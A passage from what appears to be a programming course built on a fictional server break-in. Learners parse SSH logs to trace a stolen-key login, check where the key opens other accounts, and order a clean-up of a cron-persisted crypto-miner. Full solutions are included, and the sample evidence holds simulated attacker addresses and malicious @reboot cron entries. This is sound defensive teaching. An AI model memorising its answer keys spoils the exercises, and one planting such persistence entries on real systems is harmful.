    foreach ($line in Get-Content $file.FullName) {
        if ($line -notlike "#*" -and $line -match $pattern) { "$($file.Name) $line" }
    }
}
```

## hints

- Skip lines that start with `#` before you look at anything else.
- `/dev/shm/.keep` starts with `/dev/shm/.k` too. After the folder there must be a `/`, a space or the end of the line.
- A dot means "any character" in a pattern. Escape the folder, or search for plain text.

## debrief

Read the second line again. If the folder is missing, it **downloads** the miner and runs it. Deleting the file only gets you a fresh copy. The address `203.0.113.140` belongs on your block list.

## check

- case main: three crontabs
- case edge: a dot in the folder name, and longer names

@@@ level iv-28
title: The way in
lang: any
act: 5
carry: evidence/login.txt
finding: At 23:12 on Friday somebody used deploy's own SSH key, from an address nobody knows.
concepts: SSH logs, time order, regex
read: linux-ssh, python-regex, bash-grep, ps-regex

## brief

**10:50.** `changed.txt` says when each crontab was last changed. Whoever changed it must have been logged in.

Take the user from the first line of `evidence/cron.txt`. In `auth.log`, find that user's **last accepted** login **at or before** the time their crontab changed. Print the date, time, user, address and key:

```text
Mar 14 23:12:41 deploy 203.0.113.88 SHA256:...
```

The key is the last word on the line. Everything is in March, and the lines are in time order.

## files

```file changed.txt
root Mar 02 10:00:00
deploy Mar 14 23:15:20
www-data Jan 09 08:30:00
```

```file auth.log
Mar 10 14:02:11 web02 sshd[611]: Accepted publickey for deploy from 10.8.0.4 port 50122 ssh2: RSA SHA256:mT3vQe81
Mar 14 09:30:05 web02 sshd[702]: Accepted publickey for deploy from 10.8.0.4 port 50190 ssh2: RSA SHA256:mT3vQe81
Mar 14 22:58:40 web02 sshd[798]: Failed password for root from 203.0.113.88 port 40110 ssh2
Mar 14 23:12:41 web02 sshd[811]: Accepted publickey for deploy from 203.0.113.88 port 40122 ssh2: RSA SHA256:mT3vQe81
Mar 14 23:14:02 web02 sshd[815]: Failed publickey for deploy from 192.0.2.77 port 40130 ssh2: RSA SHA256:zz91Lm00
Mar 14 23:14:50 web02 sshd[820]: Accepted publickey for backup from 10.8.0.9 port 50201 ssh2: ED25519 SHA256:p0Yh55aa
Mar 15 09:41:00 web02 sshd[930]: Accepted publickey for deploy from 10.8.0.4 port 50311 ssh2: RSA SHA256:mT3vQe81
```

```file evidence/cron.txt case=edge
www-data @reboot /var/tmp/x.d/run
```

```file changed.txt case=edge
www-data Mar 09 12:00:00
deploy Mar 01 00:00:00
```

```file auth.log case=edge
Mar 08 23:00:00 s sshd[1]: Accepted publickey for www-data from 198.51.100.1 port 1 ssh2: RSA SHA256:one
Mar 09 11:00:00 s sshd[2]: Accepted publickey for www-data2 from 198.51.100.2 port 2 ssh2: RSA SHA256:two
Mar 09 12:00:00 s sshd[3]: Accepted publickey for www-data from 198.51.100.3 port 3 ssh2: RSA SHA256:three
Mar 09 12:00:01 s sshd[4]: Accepted publickey for www-data from 198.51.100.4 port 4 ssh2: RSA SHA256:four
```

## starter

```python starter
with open("evidence/cron.txt") as f:
    user = f.readline().split()[0]

with open("changed.txt") as f:
    changed = {line.split()[0]: line.split()[1:] for line in f}   # user -> [month, day, time]
```

```bash starter
#!/bin/bash
read -r user _ < evidence/cron.txt
read -r _ month day time < <(grep "^$user " changed.txt)
```

```powershell starter
$user = (@(Get-Content evidence/cron.txt)[0] -split " ")[0]

foreach ($line in Get-Content changed.txt) {
    $name, $month, $day, $time = $line -split " "
}
```

## solution

```python solution
with open("evidence/cron.txt") as f:
    user = f.readline().split()[0]

with open("changed.txt") as f:
    changed = {line.split()[0]: line.split()[1:] for line in f}   # user -> [month, day, time]

found = None
with open("auth.log") as f:
    for line in f:
        words = line.split()
        if words[5] == "Accepted" and words[8] == user and words[1:3] <= changed[user][1:]:
            found = words

print(*found[:3], user, found[10], found[-1])
```

```bash solution
#!/bin/bash
read -r user _ < evidence/cron.txt
read -r _ month day time < <(grep "^$user " changed.txt)

awk -v user="$user" -v limit="$day $time" '
  $6 == "Accepted" && $9 == user && ($2 " " $3) <= limit { found = $1 " " $2 " " $3 " " user " " $11 " " $NF }
  END { print found }
' auth.log
```

```powershell solution
$user = (@(Get-Content evidence/cron.txt)[0] -split " ")[0]

foreach ($line in Get-Content changed.txt) {
    $name, $month, $day, $time = $line -split " "
    if ($name -eq $user) { $limit = "$day $time" }
}

foreach ($line in Get-Content auth.log) {
    $words = $line -split " "
    if ($words[5] -eq "Accepted" -and $words[8] -eq $user -and "$($words[1]) $($words[2])" -le $limit) {
        $found = "$($words[0]) $($words[1]) $($words[2]) $user $($words[10]) $($words[-1])"
    }
}
$found
```

## hints

- Split a line into words and count them. `Accepted`, the user, the address and the key are always in the same places.
- Everything is in March, so compare the day and time together as text: `14 23:12:41`.
- Keep replacing your answer as you go. The last one that fits is the one you want.

## debrief

It was not a guessed password. It was the **same key** that deploy uses every day from `10.8.0.4`, now coming from somewhere else. So the private key has been copied. The volunteer remembers: last week they put the whole project online to share it, and the key was in the folder.

## check

- case main: Friday night's logins
- case edge: a similar name, and the very same second

@@@ level iv-29
title: One key, many doors
lang: any
act: 5
carry: evidence/doors.txt
finding: The stolen key opened four accounts, and two of them were used.
concepts: SSH keys, scoping, joins
read: linux-ssh, python-collections, bash-awk, ps-collections

## brief

**11:10.** The same key may work elsewhere. Before cleaning up, find out how far this goes.

- `keys.txt` lists every key allowed on every server, as `host user key`
- `logins.txt` lists every accepted login since Friday, as `host user address`

Take the address and the key from `evidence/login.txt`. Print each place that accepts that key, sorted, with `used` if there was a login there **as that user from that address**, or `open` if not:

```text
HOST USER used
```

## files

```file keys.txt
web02 deploy SHA256:mT3vQe81
web02 backup SHA256:p0Yh55aa
web01 deploy SHA256:mT3vQe81
db01 deploy SHA256:mT3vQe81
db01 postgres SHA256:p0Yh55aa
files01 archive SHA256:mT3vQe81
files01 deploy SHA256:Qq71kk2b
```

```file logins.txt
web02 deploy 203.0.113.88
web01 deploy 10.8.0.4
files01 deploy 203.0.113.88
db01 deploy 203.0.113.88
db01 deploy 10.8.0.4
web01 deploy 203.0.113.8
```

```file evidence/login.txt case=edge
Mar 09 12:00:00 www-data 198.51.100.3 SHA256:three
```

```file keys.txt case=edge
z www-data SHA256:three
a www-data SHA256:three3
b other SHA256:three
```

```file logins.txt case=edge
b www-data 198.51.100.3
a www-data 198.51.100.3
z www-data 198.51.100.3
z www-data 198.51.100.3
```

## starter

```python starter
with open("evidence/login.txt") as f:
    month, day, time, user, address, key = f.readline().split()
```

```bash starter
#!/bin/bash
read -r month day time user address key < evidence/login.txt
```

```powershell starter
$month, $day, $time, $user, $address, $key = (@(Get-Content evidence/login.txt)[0]) -split " "
```

## solution

```python solution
with open("evidence/login.txt") as f:
    month, day, time, user, address, key = f.readline().split()

with open("logins.txt") as f:
    logins = {tuple(line.split()) for line in f}

with open("keys.txt") as f:
    doors = [line.split() for line in f]

for host, name, fingerprint in sorted(doors):
    if fingerprint == key:
        print(host, name, "used" if (host, name, address) in logins else "open")
```

```bash solution
#!/bin/bash
read -r month day time user address key < evidence/login.txt

while read -r host name fingerprint; do
  [[ $fingerprint == "$key" ]] || continue
  if grep -qxF "$host $name $address" logins.txt; then
    echo "$host $name used"
  else
    echo "$host $name open"
  fi
done < keys.txt | sort
```

```powershell solution
$month, $day, $time, $user, $address, $key = (@(Get-Content evidence/login.txt)[0]) -split " "
$logins = Get-Content logins.txt

foreach ($line in Get-Content keys.txt | Sort-Object) {
    $hostName, $name, $fingerprint = $line -split " "
    if ($fingerprint -cne $key) { continue }
    $state = if ($logins -contains "$hostName $name $address") { "used" } else { "open" }
    "$hostName $name $state"
}
```

## hints

- Compare the whole key and the whole address. `203.0.113.8` is not `203.0.113.88`.
- For each door, build the line that a login would have, `host user address`, and look for exactly that.
- In Bash, `grep -qxF` matches a whole line of plain text.

## debrief

`db01` was used too, and nobody had noticed, because nothing on it was slow. `files01 deploy` had a login from the attacker's address, but it takes a **different** key, so there may be a second way in. That is a job for after lunch, and it goes in the report.

## check

- case main: four servers
- case edge: a key that is nearly the same

@@@ level iv-30
title: In the right order
lang: any
act: 5
difficulty: boss
finding: Case closed.
concepts: everything from the case, order of clean-up
read: linux-persistence, linux-ssh, python-strings, bash-strings, ps-strings

## brief

**11:30.** Now you may clean up. The order matters: shut the door first, then stop the thing that restarts the miner, and only then the miner.

Write the plan from your evidence:

1. `block ADDRESS`: from `login.txt`
2. `remove key from USER@HOST` for each line of `doors.txt`
3. `edit crontab of USER: remove N` for each user in `cron.txt`, in the order they appear, where N is how many lines they have there
4. `kill PID on HOST`, then `delete FOLDER on HOST`, for each line of `process.txt`. The folder is the path up to the last `/`
5. `rebuild HOST` for each host that has a `used` door, sorted, with no repeats
6. `new key for USER` for each different user in `doors.txt`, sorted

Put a number in front of every line, starting from `1.`

## files

```file evidence/login.txt case=second
Mar 09 12:00:00 www-data 198.51.100.3 SHA256:three
```

```file evidence/doors.txt case=second
a zed used
b other open
b www-data used
b zed used
```

```file evidence/cron.txt case=second
www-data @reboot /var/tmp/x.d/run
root @daily /var/tmp/x.d/run
www-data * * * * * /var/tmp/x.d/run
```

```file evidence/process.txt case=second
b www-data 41 /var/tmp/x.d/run
a zed 97 /dev/shm/deep/er/run
```

## starter

```python starter
def rows(name):
    with open(f"evidence/{name}.txt") as f:
        return [line.split() for line in f]


login = rows("login")[0]      # month day time user address key
doors = rows("doors")         # host user used|open
cron = rows("cron")           # user, then the line
process = rows("process")     # host user pid path

plan = []
```

```bash starter
#!/bin/bash
# evidence/login.txt     month day time user address key
# evidence/doors.txt     host user used|open
# evidence/cron.txt      user, then the line
# evidence/process.txt   host user pid path
```

```powershell starter
$login = Get-Content evidence/login.txt       # month day time user address key
$doors = Get-Content evidence/doors.txt       # host user used|open
$cron = Get-Content evidence/cron.txt         # user, then the line
$process = Get-Content evidence/process.txt   # host user pid path

$plan = @()
```

## solution

```python solution
def rows(name):
    with open(f"evidence/{name}.txt") as f:
        return [line.split() for line in f]


login = rows("login")[0]      # month day time user address key
doors = rows("doors")         # host user used|open
cron = rows("cron")           # user, then the line
process = rows("process")     # host user pid path

plan = [f"block {login[4]}"]
plan += [f"remove key from {user}@{host}" for host, user, state in doors]

users = [row[0] for row in cron]
for user in dict.fromkeys(users):
    plan.append(f"edit crontab of {user}: remove {users.count(user)}")

for host, user, pid, path in process:
    plan.append(f"kill {pid} on {host}")
    plan.append(f"delete {path.rsplit('/', 1)[0]} on {host}")

plan += [f"rebuild {host}" for host in sorted({row[0] for row in doors if row[2] == "used"})]
plan += [f"new key for {user}" for user in sorted({row[1] for row in doors})]

for number, step in enumerate(plan, 1):
    print(f"{number}. {step}")
```

```bash solution
#!/bin/bash
cd evidence
{
  awk 'NR == 1 { print "block " $5 }' login.txt
  awk '{ print "remove key from " $2 "@" $1 }' doors.txt
  awk '
    !($1 in n) { order[++users] = $1 }
    { n[$1]++ }
    END { for (i = 1; i <= users; i++) print "edit crontab of " order[i] ": remove " n[order[i]] }
  ' cron.txt
  while read -r host user pid path; do
    echo "kill $pid on $host"
    echo "delete ${path%/*} on $host"
  done < process.txt
  awk '$3 == "used" { print "rebuild " $1 }' doors.txt | sort -u
  awk '{ print "new key for " $2 }' doors.txt | sort -u
} | awk '{ print NR ". " $0 }'
```

```powershell solution
$login = Get-Content evidence/login.txt       # month day time user address key
$doors = Get-Content evidence/doors.txt       # host user used|open
$cron = Get-Content evidence/cron.txt         # user, then the line
$process = Get-Content evidence/process.txt   # host user pid path

$plan = @("block $((@($login)[0] -split ' ')[4])")

$used = @()
$users = @()
foreach ($line in $doors) {
    $hostName, $user, $state = $line -split " "
    $plan += "remove key from $user@$hostName"
    $users += $user
    if ($state -eq "used") { $used += $hostName }
}

$owners = @($cron | ForEach-Object { ($_ -split " ")[0] })
foreach ($owner in $owners | Select-Object -Unique) {
    $plan += "edit crontab of ${owner}: remove $(@($owners -eq $owner).Count)"
}

foreach ($line in $process) {
    $hostName, $user, $procId, $path = $line -split " "
    $plan += "kill $procId on $hostName"
    $plan += "delete $($path.Substring(0, $path.LastIndexOf('/'))) on $hostName"
}

$plan += $used | Sort-Object -Unique | ForEach-Object { "rebuild $_" }
$plan += $users | Sort-Object -Unique | ForEach-Object { "new key for $_" }

$number = 0
foreach ($step in $plan) { $number++; "$number. $step" }
```

## hints

- Collect every step in one list, in order. Number them right at the end.
- For the crontabs, keep users in the order you first meet them, and count each one's lines.
- A set, `sort -u` or `Sort-Object -Unique` takes care of repeats.

## debrief

The volunteer had killed the miner first, and cron brought it back within minutes. Kill it first and you have only told the attacker that you know.

`db01` is rebuilt as well, though nothing was found on it. Somebody was logged in there, and you cannot prove that a server is clean. You can prove that a **new** one is.

What to change: keep keys out of project folders, use a different key for each server, and set an alert on the hosting bill. That bill was the first alarm to go off.

## check

- case main: the library's plan
- case second: several users, hosts and folders
